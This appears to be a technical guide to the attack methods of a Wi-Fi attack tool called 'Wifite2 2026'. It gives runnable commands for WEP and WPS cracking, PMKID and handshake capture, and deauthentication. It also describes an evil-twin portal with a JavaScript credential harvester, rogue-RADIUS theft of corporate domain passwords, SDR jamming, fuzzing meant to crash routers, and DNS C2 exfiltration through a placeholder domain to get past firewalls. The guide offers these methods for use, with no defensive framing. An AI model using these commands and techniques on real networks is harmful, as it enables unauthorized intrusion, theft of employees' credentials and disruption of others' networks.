# Wifite2 2026 — Attack Vectors Guide

> Under-the-hood technical explanation of every attack method — what's happening at the packet and RF level.

---

## Table of Contents

1. [WEP Cracking](#1-wep-cracking)
2. [WPS Pixie Dust](#2-wps-pixie-dust)
3. [WPS PIN Brute Force](#3-wps-pin-brute-force)
4. [PMKID Clientless Capture](#4-pmkid-clientless-capture)
5. [WPA/WPA2 4-Way Handshake](#5-wpawpa2-4-way-handshake)
6. [WPA3 SAE / Dragonblood](#6-wpa3-sae--dragonblood)
7. [WPA-Enterprise MSCHAPv2 Capture](#7-wpa-enterprise-mschapv2-capture)
8. [Evil Twin / Captive Portal](#8-evil-twin--captive-portal)
9. [SDR Raw RF Injection](#9-sdr-raw-rf-injection)
10. [802.11 Firmware Fuzzing](#10-80211-firmware-fuzzing)
11. [DNS C2 Post-Exploitation](#11-dns-c2-post-exploitation)

---

## 1. WEP Cracking

### Status
**Trivially broken.** WEP was deprecated by IEEE in 2004. Any WEP network is cracked in seconds.

### Protocol weakness
WEP uses RC4 with a 24-bit Initialization Vector (IV). RC4 is a stream cipher — XOR key with plaintext. IVs are transmitted in plaintext alongside each packet. With a small IV space (2²⁴ = 16 million), IVs repeat after ~5,000 packets. When two packets share an IV, an attacker can XOR them together and cancel the key stream.

### Attack
```
1. airodump-ng --channel 6 --bssid AP_MAC -w capture wlan1mon
   → collect 50,000+ IVs

2. If traffic is low: inject ARP replay to generate IVs fast:
   aireplay-ng -3 -b AP_MAC -h OUR_MAC wlan1mon

3. With enough IVs:
   aircrack-ng -b AP_MAC capture-01.cap
   → statistical attack on IV collisions → key recovered in <5 seconds
```

### Time to crack
- 40-bit WEP key: ~10,000 IVs → seconds  
- 104-bit WEP key: ~50,000 IVs → minutes at most

---

## 2. WPS Pixie Dust

### What WPS is
Wi-Fi Protected Setup — a method to connect devices by pressing a button or entering an 8-digit PIN. The 8-digit PIN is split into two halves, each verified independently (only 10⁴ + 10³ = 11,000 combinations instead of 10⁸).

### WPS Pixie Dust: the crypto flaw
During WPS negotiation:
```
Client → AP:  M1 message { E-S1, E-S2, E-Hash1, E-Hash2 }

E-S1, E-S2 = two 128-bit nonces that should be cryptographically random
E-Hash1 = HMAC-SHA256(PSK1 || PKe || PKr, E-S1)
E-Hash2 = HMAC-SHA256(PSK2 || PKe || PKr, E-S2)
```

On vulnerable routers (Broadcom, Ralink, specific firmware versions), E-S1 and E-S2 are generated with weak entropy — typically using the current timestamp or a fixed seed. The attack:
```
1. Capture M1–M3 messages from WPS exchange
2. Offline: brute-force E-S1, E-S2 possibilities (small search space)
3. Verify against E-Hash1, E-Hash2
4. When found: derive PSK1 and PSK2 → full WPS PIN → Wi-Fi PSK
```

### Time to crack
- Vulnerable routers: **0–30 seconds offline**
- Non-vulnerable routers: falls back to PIN brute force

### Tools
```bash
reaver -i wlan1mon -b AP_MAC -K 1 -vv  # -K 1 = Pixie Dust mode
# or
bully -b AP_MAC -c 6 wlan1mon --pixie
```

---

## 3. WPS PIN Brute Force

### Attack
```
8-digit PIN split into two halves:
PIN[0-3] + PIN[4-7] (last digit is checksum)

Actual search space: 10^4 * 10^3 = 11,000 combinations
(not 10^8 as originally designed)
```

The AP responses tell you which half is wrong:
```
NACK after M4 → first half wrong
NACK after M6 → second half wrong, retry second half only
```

This lets you divide-and-conquer:
1. Try all 10,000 first-half PINs → identify correct first half (~5,000 tries on average)
2. Try all 1,000 second-half PINs → success

### Lockout evasion
Many APs implement rate limiting or lockout after N failures. Wifite handles this by:
- Detecting lockout EAP-NACK patterns
- Adding configurable delay between attempts
- Rotating source MAC addresses

---

## 4. PMKID Clientless Capture

### What PMKID is
The Pairwise Master Key Identifier is sent in the first EAPOL frame of the 4-way handshake, attached directly to the association response. The AP includes it to allow clients to resume sessions.

```
PMKID = HMAC-SHA1-128(
    PMK,
    "PMK Name" || AP_MAC || STA_MAC
)
```

### Why this is attackable
The PMK IS the "key" derived from your password. PMKID is a deterministic, password-derived value attached to every association request. A dictionary attack becomes:
```
for candidate in wordlist:
    PMK = PBKDF2-HMAC-SHA1(candidate, ESSID, 4096, 32)
    PMKID = HMAC-SHA1-128(PMK, "PMK Name" + AP_MAC + STA_MAC)
    if PMKID == captured_PMKID:
        return candidate
```

### Capture process
```bash
# Capture
hcxdumptool --enable_status=1 \
            --filterlist_ap=targets.txt \
            -o capture.pcapng wlan1mon

# Convert to hashcat format
hcxpcapngtool -o hashes.hc22000 capture.pcapng

# Crack
hashcat -m 22000 hashes.hc22000 rockyou.txt -w 4
```

### Why this is better than handshake capture
- **No clients needed** — the AP sends PMKID in broadcast beacons
- **No deauthentication** — completely passive, no detection risk
- **Offline** — crack after walking away from the site

---

## 5. WPA/WPA2 4-Way Handshake

### The 4-way handshake protocol
```
AP  ──► Client: EAPOL Message 1  { ANonce = random 256-bit nonce }
Client ──► AP:  EAPOL Message 2  { SNonce, MIC=HMAC-SHA1(PTK, M2) }
AP  ──► Client: EAPOL Message 3  { GTK encrypted with PTK }
Client ──► AP:  EAPOL Message 4  { ACK }

PTK = PRF(PMK, ANonce, SNonce, AP_MAC, STA_MAC)
PMK = PBKDF2(password, ESSID, 4096, 32)
MIC = HMAC-SHA1(PTK[0:16], EAPOL_frame_bytes)
```

### Why we capture it
MIC in Message 2 depends on PTK, which depends on PMK, which depends on the password. So:
```
Candidate password → PMK → PTK → expected MIC
compare expected_MIC == captured_MIC
```

### Deauthentication trigger
```bash
# Force client reconnect (must be same channel as AP)
aireplay-ng -0 2 \     # -0 = deauth, 2 = number of packets
            -a AP_MAC \ # AP BSSID
            -c CL_MAC \ # Client MAC
            wlan1mon
```

The client receives deauth → attempts reconnect → broadcasts handshake.

### Capture validation
Not every capture is a complete handshake. Wifite validates that at minimum M1+M2 or M2+M3 are present (enough to verify MIC). Incomplete captures are rejected.

---

## 6. WPA3 SAE / Dragonblood

### WPA3 Simultaneous Authentication of Equals (SAE)
WPA3 replaces the pre-shared key exchange with a Diffie-Hellman variant called "SAE" or "Dragonfly". Key properties:
- **Forward secrecy**: each session uses a fresh key
- **PMF mandatory**: management frames are cryptographically protected
- **No PMKID** (PMKID attack doesn't apply)
- **No offline dictionary attack by design**

### Transition mode vulnerability
**Most** "WPA3" networks actually run in **WPA2/WPA3 transition mode** — they support both WPA2 and WPA3 clients simultaneously. This means:

```
AP beacon: RSN IE = [WPA3-SAE][WPA2-PSK]

Attacker approach:
1. Ignore the WPA3 capability
2. Associate as a WPA2 client
3. Capture PMKID or handshake via WPA2 path
4. Crack normally
```

Wifite 2026 automatically detects transition mode and falls back to the WPA2 attack path.

### Dragonblood attacks (CVE-2019-9494)
Side-channel timing/cache attacks against SAE. Advanced — outside scope of standard Wifite but documented in `sdr_integration.py` comments.

---

## 7. WPA-Enterprise MSCHAPv2 Capture

### Corporate 802.1X Architecture
```
Client ──── Wi-Fi ────► Access Point ──── RADIUS ────► LDAP/AD
                         (no PSK)       Authentication    Server
```

No password is stored on or near the AP. Authentication goes directly to Active Directory.

### Rogue RADIUS attack
```
1. Spin up Evil Twin AP (same ESSID as target corporate network)
   → hostapd-wpe = regular hostapd + built-in RADIUS server

2. Corporate laptops auto-probe for known ESSIDs
   → Windows/MacOS auto-connect based on SSID + security type
   → They connect to our AP because our signal is controlled

3. Client sends EAP-PEAP authentication to our RADIUS:
   Client → RADIUS: EAP-Identity { domain\username }
   Client → RADIUS: PEAP TLS ClientHello
   RADIUS → Client: TLS ServerHello (self-signed cert)
       [Some EAP clients warn user; many accept any cert]
   Client → RADIUS: MSCHAPv2 { NT-response(challenge, NT-hash(password)) }

4. hostapd-wpe logs:
   username: ACME\alice
   challenge: aa:bb:cc:dd:ee:ff:00:11
   response:  22:33:44:55:66:77:88:99:aa:bb:cc:cc:dd:ee:ff:00:11:22:33:44

5. Offline crack:
   hashcat -m 5600 acme-hashes.txt wordlist.txt
   → NT-hash recovered → plaintext Active Directory password
```

### What you get
Not just Wi-Fi access — you get the employee's **domain password**, used for:
- VPN access
- Email (Outlook / Exchange)
- SharePoint / Teams
- Internal systems (with domain credential)

---

## 8. Evil Twin / Captive Portal

### How clients connect
802.11 clients maintain a **Preferred Networks List (PNL)** — a list of previously connected SSIDs. When scanning, if a client sees a beacon with matching SSID + roughly matching security type, it auto-connects (especially on Windows without PMF).

### Evil Twin setup
```
hostapd.conf:
  interface = wlan2
  ssid = TargetNetwork    ← same as target
  channel = 6             ← same as target
  wpa = 0                 ← open (for captive portal)
```

Combined with:
```
dnsmasq.conf:
  interface = wlan2
  dhcp-range = 10.0.0.2,10.0.0.254,12h
  address=/#/10.0.0.1      ← DNS wildcard: all domains → our captive portal
```

Every domain the victim visits resolves to our server → captive portal shown.

### Portal cloning
The `portal_cloner.py` module:
1. Detects business type from ESSID keywords
2. Serves a pixel-perfect clone (Office 365, Okta, Google Workspace, etc.)
3. Injects JavaScript credential harvester in every `<form>` submit
4. When victim submits: credentials POSTed to `/capture`, victim redirected to real site
5. Credentials logged to `~/.wifite/captured_creds.jsonl`

---

## 9. SDR Raw RF Injection

### Why SDR bypasses standard limitations
Standard wireless adapters are constrained by:
- Firmware frequency plan (can't transmit on DFS channels without regulatory approval)
- Hardware channel locking (can't TX on ch6 while monitoring ch11)
- MAC address filtering at the driver level
- Rate limits enforced by firmware

HackRF One speaks **raw RF**. It doesn't know or care about 802.11 semantics. You give it complex baseband samples and it transmits them on any frequency between 1 MHz and 6 GHz.

### 802.11 frame → RF signal path
```
Python struct → raw bytes (802.11 MAC frame)
      │
GNU Radio / OFDM modulator (gr-ieee802-11)
      │
Baseband IQ samples (complex64)
      │
SoapySDR writeStream() → DAC → mixer → antenna
      │
2.437 GHz RF signal (IEEE 802.11g channel 6 format)
```

### What you can do that you can't do normally
- Inject deauth frames **from any MAC address** regardless of what the driver enforces
- Transmit **simultaneously on channel 6 and channel 11** with two SDRs
- Replay captured IQ recordings (byte-perfect frame replay, no re-parsing)
- Broadband noise jamming: emit AWGN across the entire 2.4 GHz band
- DFS channel operation without regulatory domain restrictions

---

## 10. 802.11 Firmware Fuzzing

### Target: embedded Wi-Fi driver
A typical home router runs:
```
OpenWrt / vendor Linux kernel
  └── mac80211 (kernel Wi-Fi stack)
        └── ath10k / brcmfmac / rtl8xxxu  (vendor driver)
              └── firmware blob (uploaded to chip)
```

The firmware parses incoming 802.11 frames. Parsing code is written in C, often rushing to market, minimal QA.

### Attack: malformed tagged parameters
```
Normal beacon frame (simplified):
  Frame Control | Duration | Addr1 | Addr2 | Addr3 | Seq | Body

In Body, Tagged Parameters:
  [Tag ID=0x00][Len=0x0E][14 bytes of SSID]
  [Tag ID=0x01][Len=0x08][Supported Rates]
  [Tag ID=0x03][Len=0x01][Channel]

Fuzzer transmits:
  [Tag ID=0x00][Len=0xFF][255 bytes of random data]  ← SSID stack overflow
  [Tag ID=0xDD][Len=0xFF][Broadcom OUI + 252 bytes]   ← vendor action attack
  [Tag ID=random][Len=random][random bytes × 50]       ← chaos fuzzing
```

If the driver calls `memcpy(ssid_buf, frame+ssid_offset, frame[ssid_len_field])` without checking `ssid_len_field <= 32`, it corrupts memory → panic → reboot.

### Post-crash window
After crash detection (AP BSSID disappears for 9+ seconds):
- All IoT devices (cameras, TVs, printers, smart plugs) reconnect simultaneously
- Each reconnect = 4-way handshake broadcast to capture
- Multiple handshakes captured in one ~60-second window

---

## 11. DNS C2 Post-Exploitation

### The DNS protocol as a covert channel
DNS queries go to the configured nameserver, which forwards through multiple recursive resolvers. Every query that reaches your authoritative nameserver carries:
- A subdomain you control: `<encoded-data>.c2.yourdomain.com`
- Source IP of the last resolver hop (not the original sender, but consistent per client)

### Encoding data in subdomain labels
DNS labels: each dot-separated component, 63 chars max
```
Request:  dGVzdF9kYXRh.2.abc123.rsp.c2.yourdomain.com
          ─────────────  ─  ──────  ───
          base64 chunk  seq  sid   path
```

63 chars × base64 = ~47 bytes per label. Multiple labels per query = ~140 bytes per DNS query.

### Firewall bypass
```
Corporate firewall rules:
  ✅ ALLOW: UDP/53 DNS queries (needed for internet)
  ✅ ALLOW: TCP/443 HTTPS
  ❌ BLOCK: TCP 4444 (Metasploit)
  ❌ BLOCK: TCP 8080 (beacon traffic)
  ❌ BLOCK: all outbound custom ports

DNS C2 uses ONLY port 53 UDP → passes every corporate firewall
```

Traffic analysis:
- DNS queries look like normal DNS (they are)
- Volume is tiny: one query per minute = 24 KB/day
- Query names look like subdomains of a legitimate-looking domain
- No persistent TCP connections to flag
